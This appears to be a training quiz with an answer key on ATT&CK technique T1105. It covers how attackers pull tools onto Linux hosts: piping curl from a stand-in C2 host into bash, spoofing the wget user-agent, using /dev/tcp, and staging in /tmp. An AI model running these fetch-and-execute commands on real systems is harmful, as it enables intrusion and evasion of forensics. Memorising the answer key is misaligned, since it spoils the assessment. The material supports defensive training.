# T1105 – Ingress Tool Transfer | Assessment

## MCQ 1
`curl -s http://c2/payload.sh | bash` is stealthier than `curl -o /tmp/p.sh && bash /tmp/p.sh` because:
A) curl is faster  B) The pipe method executes in memory without creating a file on disk, reducing forensic artifacts  ✅
C) It bypasses bash restrictions  D) bash cannot read from pipes

## MCQ 2
`wget -q --user-agent "Mozilla/5.0"` is used by attackers to:
A) Download faster  B) Masquerade as a legitimate browser request to bypass User-Agent-based proxy blocks  ✅
C) Enable recursive downloads  D) Set download timeouts

## MCQ 3
`/dev/tcp/host/port` in bash enables:
A) Reading local device files  B) TCP connections without external tools like netcat or curl, useful when binaries are unavailable  ✅
C) Encrypted connections  D) UDP connections

## Fill 1
`curl` flag to silence progress output (used in stealthy transfers):
**Answer:** `-s` (silent)

## Fill 2
Linux location commonly used for staging downloaded tools (world-writable, executable):
**Answer:** `/tmp` or `/dev/shm`
